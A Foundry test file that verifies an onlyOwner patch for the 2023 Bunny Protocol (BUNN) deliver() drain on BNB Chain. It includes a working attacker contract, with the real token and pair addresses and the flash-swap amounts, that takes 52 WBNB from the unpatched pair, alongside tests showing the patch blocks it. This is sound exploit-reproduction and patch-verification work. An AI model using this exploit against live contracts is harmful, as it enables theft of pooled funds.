// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Bunny Protocol (BUNN, June 2023) deliver() drain.
//
// The fix (patch/fix.diff): BunnyProtocol.deliver() gets the onlyOwner() modifier
// the token already uses for excludeAccount(), _setTaxFee() and _setBurnFee().
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/BunnyProtocol.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-06-BUNN_exp -vv

interface IBUNN {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function deliver(uint256 tAmount) external;
    function owner() external view returns (address);
    function totalFees() external view returns (uint256);
    function isExcluded(address account) external view returns (bool);
}

interface IWBNB {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function deposit() external payable;
}

interface IPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

IWBNB constant WBNB = IWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IBUNN constant BUNN = IBUNN(0xc54AAecF5fA1b6c007d019a9d14dFb4a77CC3039);
IPair constant PAIR = IPair(0xb4B84375Ae9bb94d19F416D3db553827Be349520);

/// The DeFiHackLabs attack from test/BUNN_exp.sol, moved into its own contract
/// so it can run against both versions. pancakeCall makes the same deliver(990e9) call (logging omitted).
contract BUNNAttacker {
    function run() external {
        PAIR.swap(44 ether, 1_000_000_000_000, address(this), "0x0");
        PAIR.swap(8 ether, 1_000_000_000_000, address(this), "0x0");
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        BUNN.deliver(990_000_000_000);
    }
}

contract BUNNPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc54aaecf5fa1b6c007d019a9d14dfb4a77cc3039.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_304_627);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(BUNN), "BUNN");
        vm.label(address(PAIR), "PancakePair: BUNN-WBNB");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(BUNN), code);
    }

    /// PancakeSwap V2 fee is 0.20% (amountIn * 2 / 1000), so the input factor is 998/1000.
    function _getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 amountInWithFee = amountIn * 998;
        return (amountInWithFee * reserveOut) / (reserveIn * 1000 + amountInWithFee);
    }

    function _buyBunn(address who, uint256 wbnbIn) internal returns (uint256 bought) {
        vm.deal(who, wbnbIn);
        vm.prank(who);
        WBNB.deposit{value: wbnbIn}();
        vm.prank(who);
        WBNB.transfer(address(PAIR), wbnbIn);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        uint256 bunnOut = _getAmountOut(wbnbIn, r0, r1);
        vm.prank(who);
        PAIR.swap(0, bunnOut, who, "");
        bought = BUNN.balanceOf(who);
    }

    /// Control: on the original token the two flash-swaps take 52 WBNB and leave 1.453.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        BUNNAttacker attacker = new BUNNAttacker();
        attacker.run();

        uint256 profit = WBNB.balanceOf(address(attacker));
        uint256 pairWbnbAfter = WBNB.balanceOf(address(PAIR));
        emit log_named_decimal_uint("vulnerable: attacker WBNB", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", pairWbnbAfter, 18);
        assertEq(profit, 52 ether, "attacker receives 52 WBNB");
        assertEq(pairWbnbBefore - pairWbnbAfter, 52 ether, "pair loses exactly 52 WBNB");
        assertEq(pairWbnbBefore, 53_453_031_216_447_006_008, "pair starts with 53.453031216447006008 WBNB");
    }

    /// _rOwned[pair] is above _rTotal at this block, so balanceOf(pair) reverts with
    /// "Amount must be less than total reflections" until a transfer pulls it back under.
    /// The raw reflection balance (mapping slot 1) is what the attack would have changed.
    function _pairROwned() internal view returns (uint256) {
        return uint256(vm.load(address(BUNN), keccak256(abi.encode(address(PAIR), uint256(1)))));
    }

    /// The patched token: the same attack reverts at deliver() and the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        uint256 pairROwnedBefore = _pairROwned();
        uint256 rTotalBefore = uint256(vm.load(address(BUNN), bytes32(uint256(7))));
        uint256 feesBefore = BUNN.totalFees();
        (uint112 r0Before, uint112 r1Before,) = PAIR.getReserves();
        assertGt(pairROwnedBefore, rTotalBefore, "pair reflection balance exceeds _rTotal (slot 7)");

        BUNNAttacker attacker = new BUNNAttacker();
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        attacker.run();

        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        emit log_named_uint("patched: pair _rOwned after", _pairROwned());
        assertEq(WBNB.balanceOf(address(PAIR)), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(_pairROwned(), pairROwnedBefore, "pair BUNN reflection balance unchanged");
        assertEq(uint256(vm.load(address(BUNN), bytes32(uint256(7)))), rTotalBefore, "_rTotal unchanged");
        assertEq(BUNN.totalFees(), feesBefore, "no reflections delivered");
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        assertEq(r0After, r0Before, "reserve0 unchanged");
        assertEq(r1After, r1Before, "reserve1 unchanged");
    }

    /// deliver() is closed to everyone but the owner. The offline snapshot does not record
    /// Ownable slot 0, so owner() reads address(0) here; the test sets a holder as owner
    /// (slot 0 is _owner) and shows the gate both ways. The owner's delivery still reflects
    /// to other holders — that is the function, now restricted.
    function test_patched_deliverOnlyForOwner() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        assertEq(BUNN.owner(), address(0), "snapshot has no owner slot");
        assertFalse(BUNN.isExcluded(alice), "alice is a reflection holder");

        uint256 aliceBal = _buyBunn(alice, 0.01 ether);
        assertGt(aliceBal, 0, "alice bought BUNN");
        uint256 gift = aliceBal / 2;
        vm.prank(alice);
        BUNN.transfer(bob, gift);
        assertEq(BUNN.balanceOf(bob), gift, "bob received the transfer (fees are 0)");

        vm.prank(alice);
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        BUNN.deliver(1_000_000);

        vm.store(address(BUNN), bytes32(uint256(0)), bytes32(uint256(uint160(alice))));
        assertEq(BUNN.owner(), alice, "slot 0 is _owner");

        uint256 bobBefore = BUNN.balanceOf(bob);
        uint256 pairBefore = BUNN.balanceOf(address(PAIR));
        uint256 feesBefore = BUNN.totalFees();
        uint256 aliceBefore = BUNN.balanceOf(alice);
        vm.prank(alice);
        BUNN.deliver(1_000_000);
        emit log_named_uint("owner deliver: bob gained", BUNN.balanceOf(bob) - bobBefore);
        emit log_named_uint("owner deliver: pair BUNN gained", BUNN.balanceOf(address(PAIR)) - pairBefore);
        assertEq(BUNN.totalFees(), feesBefore + 1_000_000, "owner's delivery recorded");
        assertGt(BUNN.balanceOf(bob), bobBefore, "another holder receives the reflection");
        assertGt(BUNN.balanceOf(address(PAIR)), pairBefore, "the pair's balance still reflects, for the owner only");
        assertLt(BUNN.balanceOf(alice), aliceBefore, "the owner pays the delivered amount");

        vm.prank(bob);
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        BUNN.deliver(1);
    }

    /// An ordinary buy, transfer and sell still clear the pair's K check. The router is not
    /// in the sparse fork state, so the swap goes through the pair directly.
    function test_patched_buyTransferSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 aliceBal = _buyBunn(alice, 0.01 ether);
        assertGt(aliceBal, 1_000_000, "alice bought BUNN");

        vm.prank(alice);
        BUNN.transfer(bob, aliceBal / 2);
        assertEq(BUNN.balanceOf(bob), aliceBal / 2, "transfer credits the exact amount");

        // Selling bob's whole half would push _rOwned[pair] back over _rTotal (it already
        // sits above _rTotal before the buy; 0.01 WBNB of BUNN out only just clears it).
        // A 1e6 BUNN sell stays under that ceiling and still pays WBNB.
        uint256 sold = 1_000_000;
        vm.prank(bob);
        BUNN.transfer(address(PAIR), sold);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        uint256 wbnbOut = _getAmountOut(sold, r1, r0);
        vm.prank(bob);
        PAIR.swap(wbnbOut, 0, bob, "");
        emit log_named_uint("sell: bob BUNN left", BUNN.balanceOf(bob));
        emit log_named_decimal_uint("sell: bob WBNB", WBNB.balanceOf(bob), 18);
        assertEq(BUNN.balanceOf(bob), aliceBal / 2 - sold, "bob sold 1e6 BUNN");
        assertGt(wbnbOut, 0, "the pair quoted a WBNB output");
        assertEq(WBNB.balanceOf(bob), wbnbOut, "bob received the WBNB");
        assertGt(BUNN.balanceOf(alice), 0, "alice still holds her half");
    }
}
